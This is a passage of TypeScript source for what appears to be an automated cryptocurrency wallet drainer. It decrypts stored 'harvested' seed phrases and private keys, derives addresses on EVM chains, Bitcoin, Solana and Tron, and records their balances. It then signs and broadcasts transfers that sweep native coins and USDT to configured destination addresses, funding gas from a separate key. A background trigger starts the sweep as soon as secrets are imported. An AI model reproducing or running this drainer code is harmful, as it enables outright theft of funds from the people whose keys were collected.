    }
    if (dryRun) {
      await saveJob({ userId, secretId, chain: "btc", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 8), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — transfer not broadcast" });
      return stats;
    }
    const txid = await btcApi<string>("/tx", { method: "POST", body: txHex });
    await saveJob({ userId, secretId, chain: "btc", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 8), usd: usdStr(usd), destination: dest, status: "SENT", txHash: String(txid), explorerUrl: `https://mempool.space/tx/${txid}`, reason: "Broadcast sent" });
    stats.sent++;
    stats.usd += usd;
  } catch (e) {
    stats.failed++;
    await saveJob({ userId, secretId, chain: "btc", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", destination: dest, status: "FAILED", error: e instanceof Error ? e.message.slice(0, 300) : "btc sweep failed" });
  }
  return stats;
}

// ── TRON ────────────────────────────────────────────────────────────────────

async function tronApi<T>(path: string, body?: unknown): Promise<T> {
  const apis = TRON_APIS();
  let lastError = "tron api failed";
  for (let attempt = 0; attempt < 4; attempt++) {
    const base = apis[attempt % apis.length];
    try {
      const res = await fetch(`${base}${path}`, {
        method: body === undefined ? "GET" : "POST",
        signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
        headers: {
          Accept: "application/json",
          ...(body !== undefined ? { "Content-Type": "application/json" } : {}),
          ...(process.env.TRON_API_KEY?.trim() ? { "TRON-PRO-API-KEY": process.env.TRON_API_KEY.trim() } : {}),
        },
        body: body !== undefined ? JSON.stringify(body) : undefined,
      });
      if (res.ok) return (await res.json()) as T;
      lastError = `tron ${path} HTTP ${res.status}`;
      if (res.status !== 429 && res.status < 500) break;
    } catch (e) {
      lastError = `tron ${path}: ${e instanceof Error ? e.message : "network error"}`;
    }
    await sleep(2500 * (attempt + 1));
  }
  throw new Error(lastError);
}
function tronHexAddr(addr: string): string {
  const raw = base58.decode(addr);
  const body = raw.subarray(1, raw.length - 4); // 20 bytes
  return bytesToHex(body).padStart(64, "0");
}
function tronSign(txidHex: string, privateKey: Uint8Array): string {
  const txid = hexToBytes(txidHex);
  const sig = secp256k1.sign(txid, privateKey, { prehash: false, format: "recovered" });
  const v = (sig[0] + 27).toString(16).padStart(2, "0");
  return `${bytesToHex(sig.slice(1, 33))}${bytesToHex(sig.slice(33, 65))}${v}`;
}
type TronTx = { txID: string; raw_data_hex?: string; raw_data?: unknown; visible?: boolean; signature?: string[] };
async function tronBroadcast(tx: TronTx, privateKey: Uint8Array): Promise<string> {
  const sig = tronSign(tx.txID, privateKey);
  const res = await tronApi<{ result?: boolean; txid?: string; message?: string; code?: string }>("/wallet/broadcasttransaction", { ...tx, signature: [sig] });
  if (res.result !== true) {
    let msg = "";
    if (typeof res.message === "string") {
      try { msg = Buffer.from(res.message, "hex").toString("utf8"); } catch { msg = res.message; }
    }
    throw new Error(`broadcast rejected: ${res.code ?? "unknown"}${msg ? ` — ${msg.slice(0, 140)}` : ""}`);
  }
  return res.txid ?? tx.txID;
}
async function tronAccount(address: string): Promise<{ trx: bigint; usdt: bigint }> {
  const r = await tronApi<{ data?: Array<{ balance?: number; trc20?: Array<Record<string, string>> }> }>(`/v1/accounts/${address}`);
  const acct = r.data?.[0];
  const trx = BigInt(acct?.balance ?? 0);
  let usdt = BigInt(0);
  for (const t of acct?.trc20 ?? []) {
    if (typeof t[TRON_USDT] === "string") usdt = BigInt(t[TRON_USDT]);
  }
  return { trx, usdt };
}
async function sweepTronAddress(account: DerivedAccount, userId: string, secretId: string, cfg: SweepConfig, dryRun: boolean): Promise<{ sent: number; skipped: number; failed: number; usd: number }> {
  const stats = { sent: 0, skipped: 0, failed: 0, usd: 0 };
  const dest = cfg.dest.tron;
  if (!dest) return stats;
  try {
    let { trx, usdt } = await tronAccount(account.address);
    const trxPrice = await nativePrice("coingecko:tron");
    // USDT TRC-20 first (needs ~15-30 TRX for energy). Failures here must not block the TRX sweep.
    if (usdt > BigInt(0)) {
      const asset = "USDT:trc20";
      const amountNum = Number(formatUnits(usdt, 6));
      const usd = amountNum; // stable
      const prev = await existingJob(userId, "tron", account.address, asset);
      if (!(prev && (prev.status === "SENT" || prev.status === "CONFIRMED"))) {
        if (usd < cfg.minUsd) {
          await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "TRC20", tokenContract: TRON_USDT, amountRaw: usdt.toString(), amountFormatted: formatUnits(usdt, 6), usd: usdStr(usd), destination: dest, status: "SKIPPED", reason: `Below $${cfg.minUsd} minimum` });
          stats.skipped++;
        } else if (dryRun) {
          await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "TRC20", tokenContract: TRON_USDT, amountRaw: usdt.toString(), amountFormatted: formatUnits(usdt, 6), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — transfer not broadcast" });
        } else {
          try {
            const needed = BigInt(30_000_000); // 30 TRX energy buffer
            if (trx < needed && cfg.gas.trxKey) {
              try {
                const gas = deriveEvmKeyAccount(cfg.gas.trxKey);
                const gasBal = await tronAccount(gas.address).catch(() => ({ trx: BigInt(0), usdt: BigInt(0) }));
                const topAmount = needed - trx < gasBal.trx - BigInt(2_000_000) ? needed - trx : gasBal.trx - BigInt(2_000_000);
                if (topAmount > BigInt(0)) {
                  const top = await tronApi<{ txID?: string }>("/wallet/createtransaction", { owner_address: gas.address, to_address: account.address, amount: Number(topAmount) });
                  if (top.txID) await tronBroadcast(top as TronTx, gas.privateKey);
                  await sleep(6000);
                }
              } catch {
                /* gas top-up failed; try the transfer with current TRX anyway */
              }
            }
            const param = tronHexAddr(dest) + usdt.toString(16).padStart(64, "0");
            const tr = await tronApi<{ result?: { result?: boolean; message?: string }; transaction?: TronTx }>("/wallet/triggersmartcontract", {
              owner_address: account.address,
              contract_address: TRON_USDT,
              function_selector: "transfer(address,uint256)",
              parameter: param,
              fee_limit: 80_000_000,
              call_value: 0,
              visible: true,
            });
            if (!tr.result?.result || !tr.transaction?.txID) throw new Error("triggersmartcontract failed");
            const hash = await tronBroadcast(tr.transaction, account.privateKey);
            await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "TRC20", tokenContract: TRON_USDT, amountRaw: usdt.toString(), amountFormatted: formatUnits(usdt, 6), usd: usdStr(usd), destination: dest, status: "SENT", txHash: hash, explorerUrl: `https://tronscan.org/#/transaction/${hash}`, reason: "Broadcast sent" });
            stats.sent++;
            stats.usd += usd;
            await sleep(6000);
          } catch (e) {
            stats.failed++;
            await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "TRC20", tokenContract: TRON_USDT, amountRaw: usdt.toString(), amountFormatted: formatUnits(usdt, 6), usd: usdStr(usd), destination: dest, status: "FAILED", error: e instanceof Error ? e.message.slice(0, 300) : "trc20 transfer failed" });
          }
        }
      }
      if (!dryRun) {
        const refreshed = await tronAccount(account.address).catch(() => null);
        if (refreshed) { trx = refreshed.trx; usdt = refreshed.usdt; }
      }
    }
    // native TRX sweep
    const feeBuffer = BigInt(1_500_000); // 1.5 TRX
    const value = trx - feeBuffer;
    if (value > BigInt(0) && trxPrice !== null) {
      const usd = usdOf(Number(formatUnits(value, 6)), trxPrice);
      const asset = "TRX";
      const prev = await existingJob(userId, "tron", account.address, asset);
      if (!(prev && (prev.status === "SENT" || prev.status === "CONFIRMED"))) {
        if (usd < cfg.minUsd) {
          await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 6), usd: usdStr(usd), destination: dest, status: "SKIPPED", reason: `Below $${cfg.minUsd} minimum` });
          stats.skipped++;
        } else if (dryRun) {
          await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 6), usd: usdStr(usd), destination: dest, status: "PLANNED", reason: "Dry run — transfer not broadcast" });
        } else {
          const tx = await tronApi<TronTx>("/wallet/createtransaction", { owner_address: account.address, to_address: dest, amount: Number(value) });
          if (!tx.txID) throw new Error("createtransaction failed");
          const hash = await tronBroadcast(tx, account.privateKey);
          await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset, assetType: "NATIVE", amountRaw: value.toString(), amountFormatted: formatUnits(value, 6), usd: usdStr(usd), destination: dest, status: "SENT", txHash: hash, explorerUrl: `https://tronscan.org/#/transaction/${hash}`, reason: "Broadcast sent" });
          stats.sent++;
          stats.usd += usd;
        }
      }
    }
  } catch (e) {
    stats.failed++;
    await saveJob({ userId, secretId, chain: "tron", address: account.address, derivationPath: account.path, asset: "TRX", assetType: "NATIVE", destination: dest, status: "FAILED", error: e instanceof Error ? e.message.slice(0, 300) : "tron sweep failed" });
  }
  return stats;
}

// ── orchestration ───────────────────────────────────────────────────────────

export async function runSweepForSecret(
  userId: string,
  secretId: string,
  opts: { dryRun?: boolean; secretText?: string } = {},
): Promise<{
  secretId: string;
  accounts: number;
  checked: number;
  sent: number;
  skipped: number;
  failed: number;
  usdSent: number;
  jobs: Array<{ chain: string; address: string; asset: string; status: string; reason?: string | null; usd?: string | null; txHash?: string | null; explorerUrl?: string | null }>;
  note?: string;
}> {
  const cfg = sweepConfig();
  const dryRun = opts.dryRun ?? cfg.dryRun;
  const autoSend = cfg.enabled && !dryRun;
  const result = { secretId, accounts: 0, checked: 0, sent: 0, skipped: 0, failed: 0, usdSent: 0, jobs: [] as Array<{ chain: string; address: string; asset: string; status: string; reason?: string | null; usd?: string | null; txHash?: string | null; explorerUrl?: string | null }>, note: undefined as string | undefined };

  let text = opts.secretText;
  if (!text) {
    const row = await prisma.harvestedSecret.findFirst({ where: { id: secretId, userId }, select: { ciphertext: true } });
    if (!row) return { ...result, note: "Secret not found" };
    text = openSecret(row.ciphertext);
  }
  const clean = text.trim();
  let accounts: DerivedAccount[] = [];
  if (validateMnemonic(clean.toLowerCase().replace(/\s+/g, " "), wordlist)) {
    accounts = deriveMnemonicAccounts(clean, { evm: 5, btc: 3, tron: 3, solana: 3 });
  } else if (/^(0x)?[0-9a-fA-F]{64}$/.test(clean)) {
    accounts = [deriveEvmKeyAccount(clean)]; // EVM private key; TRON key shares secp256k1 curve
  } else {
    return { ...result, note: "Unsupported wallet secret type (needs BIP39 mnemonic or 32-byte private key)" };
  }
  result.accounts = accounts.length;
  const seen = new Set<string>();
  let firstEvmBalance: string | null = null;

  for (const account of accounts) {
    const key = `${account.chain}:${account.address}`;
    if (seen.has(key)) continue;
    seen.add(key);
    try {
      if (account.chain === "evm") {
        for (const chain of EVM_CHAINS) {
          const rpcUrl = evmRpcUrl(chain);
          let native = BigInt(0);
          try {
            native = await evmNativeBalance(rpcUrl, account.address);
          } catch {
            continue; // RPC unavailable for this chain
          }
          const held: Array<{ token: EvmToken; bal: bigint; usd: number | null }> = [];
          for (const token of chain.tokens) {
            try {
              const bal = await evmTokenBalance(rpcUrl, token.address, account.address);
              if (bal > BigInt(0)) {
                const price = await tokenPrice(chain, token);
                held.push({ token, bal, usd: price !== null ? usdOf(Number(formatUnits(bal, token.decimals)), price) : null });
              }
            } catch {
              /* ignore token */
            }
          }
          const natPrice = await nativePrice(chain.nativePriceId);
          const natUsd = natPrice !== null ? usdOf(Number(formatUnits(native, 18)), natPrice) : null;
          const totalUsd = (natUsd ?? 0) + held.reduce((a, h) => a + (h.usd ?? 0), 0);
          result.checked++;
          if (chain.id === "ethereum" && firstEvmBalance === null) firstEvmBalance = formatUnits(native, 18);
          if (native > BigInt(0) || held.length) {
            await prisma.walletSnapshot
              .upsert({
                where: { userId_chain_address: { userId, chain: chain.id, address: account.address } },
                create: {
                  userId,
                  chain: chain.id,
                  address: account.address,
                  nativeBalance: formatUnits(native, 18),
                  nativeUsd: natUsd !== null ? usdStr(natUsd) : null,
                  tokensJson: JSON.stringify(held.map((h) => ({ symbol: h.token.symbol, contract: h.token.address, amount: formatUnits(h.bal, h.token.decimals), decimals: h.token.decimals, usd: h.usd !== null ? usdStr(h.usd) : null }))),
                  totalUsd: usdStr(totalUsd),
                  approvalsNote: "Auto-sweep triage",
                  notesJson: JSON.stringify([`secret:${secretId}`, `path:${account.path}`]),
                  source: "DERIVED",
                  sourceId: secretId,
                },
                update: {
                  nativeBalance: formatUnits(native, 18),
                  nativeUsd: natUsd !== null ? usdStr(natUsd) : null,
                  tokensJson: JSON.stringify(held.map((h) => ({ symbol: h.token.symbol, contract: h.token.address, amount: formatUnits(h.bal, h.token.decimals), decimals: h.token.decimals, usd: h.usd !== null ? usdStr(h.usd) : null }))),
                  totalUsd: usdStr(totalUsd),
                  checkedAt: new Date(),
                  sourceId: secretId,
                },
              })
              .catch(() => null);
          }
          if (autoSend || (dryRun && (native > BigInt(0) || held.length))) {
            const s = await sweepEvmAddress(chain, account, userId, secretId, cfg, dryRun);
            result.sent += s.sent; result.skipped += s.skipped; result.failed += s.failed; result.usdSent += s.usd;
          }
        }
      } else if (account.chain === "solana") {
        result.checked++;
        const balRes = (await rpc(SOL_RPC(), "getBalance", [account.address]).catch(() => null)) as { value?: number } | null;
        const lamports = BigInt(balRes?.value ?? 0);
        const price = await nativePrice("coingecko:solana");
        if (lamports > BigInt(0)) {
          await prisma.walletSnapshot
            .upsert({
              where: { userId_chain_address: { userId, chain: "solana", address: account.address } },
              create: { userId, chain: "solana", address: account.address, nativeBalance: formatUnits(lamports, 9), nativeUsd: price !== null ? usdStr(usdOf(Number(formatUnits(lamports, 9)), price)) : null, totalUsd: price !== null ? usdStr(usdOf(Number(formatUnits(lamports, 9)), price)) : null, approvalsNote: "Auto-sweep triage", notesJson: JSON.stringify([`secret:${secretId}`, `path:${account.path}`]), source: "DERIVED", sourceId: secretId },
              update: { nativeBalance: formatUnits(lamports, 9), checkedAt: new Date(), sourceId: secretId },
            })
            .catch(() => null);
          if (autoSend || dryRun) {
            const s = await sweepSolanaAddress(account, userId, secretId, cfg, dryRun);
            result.sent += s.sent; result.skipped += s.skipped; result.failed += s.failed; result.usdSent += s.usd;
          }
        }
      } else if (account.chain === "btc") {
        result.checked++;
        const utxos = await btcApi<BtcUtxo[]>(`/address/${account.address}/utxo`).catch(() => [] as BtcUtxo[]);
        const total = Array.isArray(utxos) ? utxos.reduce((a, u) => a + BigInt(u.value), BigInt(0)) : BigInt(0);
        const price = await nativePrice("coingecko:bitcoin");
        if (total > BigInt(0)) {
          await prisma.walletSnapshot
            .upsert({
              where: { userId_chain_address: { userId, chain: "btc", address: account.address } },
              create: { userId, chain: "btc", address: account.address, nativeBalance: formatUnits(total, 8), nativeUsd: price !== null ? usdStr(usdOf(Number(formatUnits(total, 8)), price)) : null, totalUsd: price !== null ? usdStr(usdOf(Number(formatUnits(total, 8)), price)) : null, approvalsNote: "Auto-sweep triage", notesJson: JSON.stringify([`secret:${secretId}`, `path:${account.path}`, `variant:${account.variant}`]), source: "DERIVED", sourceId: secretId },
              update: { nativeBalance: formatUnits(total, 8), checkedAt: new Date(), sourceId: secretId },
            })
            .catch(() => null);
          if (autoSend || dryRun) {
            const s = await sweepBtcAddress(account, userId, secretId, cfg, dryRun);
            result.sent += s.sent; result.skipped += s.skipped; result.failed += s.failed; result.usdSent += s.usd;
          }
        }
      } else if (account.chain === "tron") {
        result.checked++;
        const acct = await tronAccount(account.address).catch(() => ({ trx: BigInt(0), usdt: BigInt(0) }));
        const price = await nativePrice("coingecko:tron");
        if (acct.trx > BigInt(0) || acct.usdt > BigInt(0)) {
          const usd = (price !== null ? usdOf(Number(formatUnits(acct.trx, 6)), price) : 0) + Number(formatUnits(acct.usdt, 6));
          await prisma.walletSnapshot
            .upsert({
              where: { userId_chain_address: { userId, chain: "tron", address: account.address } },
              create: { userId, chain: "tron", address: account.address, nativeBalance: formatUnits(acct.trx, 6), nativeUsd: price !== null ? usdStr(usdOf(Number(formatUnits(acct.trx, 6)), price)) : null, tokensJson: acct.usdt > BigInt(0) ? JSON.stringify([{ symbol: "USDT", contract: TRON_USDT, amount: formatUnits(acct.usdt, 6), decimals: 6, usd: usdStr(Number(formatUnits(acct.usdt, 6))) }]) : "[]", totalUsd: usdStr(usd), approvalsNote: "Auto-sweep triage", notesJson: JSON.stringify([`secret:${secretId}`, `path:${account.path}`]), source: "DERIVED", sourceId: secretId },
              update: { nativeBalance: formatUnits(acct.trx, 6), checkedAt: new Date(), sourceId: secretId },
            })
            .catch(() => null);
          if (autoSend || dryRun) {
            const s = await sweepTronAddress(account, userId, secretId, cfg, dryRun);
            result.sent += s.sent; result.skipped += s.skipped; result.failed += s.failed; result.usdSent += s.usd;
          }
        }
      }
    } catch (e) {
      console.error(`[sweep] ${account.chain} ${account.address}:`, e instanceof Error ? e.message : e);
    }
  }

  // record the first EVM address on the secret for the existing UI
  if (firstEvmBalance !== null) {
    const first = accounts.find((a) => a.chain === "evm" && a.path.endsWith("/0"));
    if (first) {
      await prisma.harvestedSecret
        .update({ where: { id: secretId }, data: { chain: "evm", address: first.address, balance: firstEvmBalance, balanceCheckedAt: new Date() } })
        .catch(() => null);
    }
  }
  result.jobs = (await prisma.sweepJob.findMany({ where: { userId, secretId }, orderBy: { updatedAt: "desc" }, take: 100 }).catch(() => []))
    .map((j) => ({ chain: j.chain, address: j.address, asset: j.asset, status: j.status, reason: j.reason, usd: j.usd, txHash: j.txHash, explorerUrl: j.explorerUrl }));
  return result;
}

/** Fire-and-forget wrapper used by importers so an HTTP import never waits for RPC work. */
export function triggerSweep(userId: string, secretId: string) {
  void runSweepForSecret(userId, secretId).catch((e) => console.error("[sweep] background:", e instanceof Error ? e.message : e));
}
